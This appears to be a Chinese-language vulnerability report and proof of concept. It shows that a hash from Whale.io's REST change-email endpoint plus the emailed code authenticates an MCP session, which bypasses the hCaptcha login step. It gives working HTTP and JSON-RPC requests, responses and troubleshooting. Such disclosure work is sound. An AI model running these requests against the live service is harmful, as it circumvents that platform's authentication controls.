# Whale.io MCP 邮箱 OTP 认证绕过（REST change-email 签发的 hash 被 MCP 接受）

## 结论

`api.playwhale.io/mcp` 的 `auth_verify_email_otp` 与 REST 的邮箱验证码记录**同源**。
REST `POST https://api.whale.io/auth/change-email` 只要一个已登录玩家会话（`token_v2`），
就能签发 `base64(userId + uuid)` 形式的 hash，并把 6 位验证码投递到**客户端指定的新邮箱**，
整个过程不需要 `validatedActionToken`、不需要 2FA、不需要 hCaptcha。
把这份 hash + 码交给 MCP 的 `tools/call auth_verify_email_otp`，即得到完全认证的 MCP 会话，
从而完全跳过 MCP 登录首步 `auth_login_email_otp` 的 hCaptcha 门。

影响面：**限同账号**（hash 绑定会话 sub），不构成跨账号接管。
但 MCP 与 REST 两条认证链路的边界被打破，且 change-email 签发不要求第二因子。
另外 MCP 与 REST 钱包后端同源（`withdraw_request` 错误码逐一相同），
MCP **不能**作为出款旁路。

## 前置条件

1. 一个有效玩家会话 `token_v2`（PoC 用受控账号，邮箱已验证、APP 2FA 关闭）。
2. 一个可读收件邮箱（一次性/公共邮箱即可，因为码会发到我们指定的地址）。
3. 能直连 `api.playwhale.io:443`；代理出口可能落到不同边缘，建议固定出口或用
   `curl --noproxy '*'` 直连，便于对比回显。

## 复现步骤

### 1) 用玩家会话签发邮箱验证 hash（REST）

```http
POST /auth/change-email HTTP/1.1
Host: api.whale.io
Cookie: token_v2=<玩家会话>
X-Device: WEB
Content-Type: application/json

{"email":"<可控邮箱>"}
```

返回：

```json
{"hash":"<base64(userId + uuid)>"}
```

该 hash 解码即 `"<userId>" + "<uuid>"`。**未提交 `validatedActionToken`，也未出现 hCaptcha 挑战。**

### 2) 从邮箱读取 6 位码

收件主题：`Welcome to Whale.io – Verify your Account`，正文中 `class="code"` 的 6 位字符串即为验证码。

### 3) 匿名建立 MCP 传输会话

```http
POST /mcp HTTP/1.1
Host: api.playwhale.io
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"probe","version":"1.0"}}}
```

响应头返回 `mcp-session-id`。此步**无需任何凭据**。

### 4) 用 REST 的 hash+码完成 MCP 认证

```http
POST /mcp HTTP/1.1
Host: api.playwhale.io
Mcp-Session-Id: <上一步的 session id>
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"auth_verify_email_otp","arguments":{"hash":"<步骤1的 hash>","code":"<步骤2的码>"}}}
```

返回（SSE）：

```text
event: message
data: {"result":{"content":[{"type":"text","text":"{\n  \"userId\": <sub>,\n  \"message\": \"Successfully authenticated.\"\n}"}]},"jsonrpc":"2.0","id":9}
```

### 5) 验证会话已持久认证

复用同一个 `Mcp-Session-Id`：

```json
{"jsonrpc":"2.0","id":9,"method":"tools/call","params":{"name":"wallet_get_balances","arguments":{}}}
```

返回资金数据（示例结构）：

```json
[{"currency":"WHALE","balance":1130000000000,"withdrawableBalance":1130000000000}]
```

再调 `withdraw_history` → `{"withdrawals":[]}`，证明会话仍处于认证态，而不是单次令牌。

## 判据

- **成立**：`auth_verify_email_otp` 返回 `"Successfully authenticated."` 且带正确的 `userId`；
  同一 `Mcp-Session-Id` 随后能调用 `wallet_get_balances` / `withdraw_history` /
  `wallet_get_deposit_history` 等需认证工具。
- **阴性对照**：伪造 hash 或约 3 秒前签发（已被覆盖）的另一组 hash+码 → `"Verification failed: Can not authenticate"`，
  说明服务端确实按 hash 查库、单个活动 pending。
- **匿名对照**：无 Cookie `POST /auth/change-email` → `401 {"message":"Unauthorized"}`。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| `Can not authenticate` | hash 与码不配对；或该账号已签发过更新的验证码，旧 hash 被作废（每个账号只保留最新一个 pending） |
| 收不到邮件 | 邮箱被目标方丢弃/限流；换一个公共邮箱重签 |
| MCP `initialize` 返回 406/400 | 缺 `Accept: application/json, text/event-stream`，或没带 `Content-Type: application/json` |
| `406 Email already linked` | 走了 `POST /auth/verify-email`；账号已有 verifiedEmail 时该接口恒定 406，应改走 `/auth/change-email` |
| 换代理后行为不一致 | 平台代理落到不同边缘节点；固定出口或 `--noproxy '*'` 直连 |

## 边界与不可越过的点

- hash 绑定的是**当前会话的 sub**，所以只能认证同一账号，无法接管他人账号。
- `withdraw_request` 在 MCP 与 REST 上的错误码完全一致（如 WHALE 币种 → `UNSUPPORTED_NETWORK_OR_CURRENCY`，
  USDT 零余额 → `BALANCE_NOT_FOUND`），MCP 不提供额外出款能力。

## 原始请求/回包落盘

`data/tasks/68/i21762/`：`s5_result.json`、`codes.json`、`s7_mcp_verify.json`、
`s9_deposit_enum.json`、`s11_withdraw_diff.json`、`s13_history.py`。
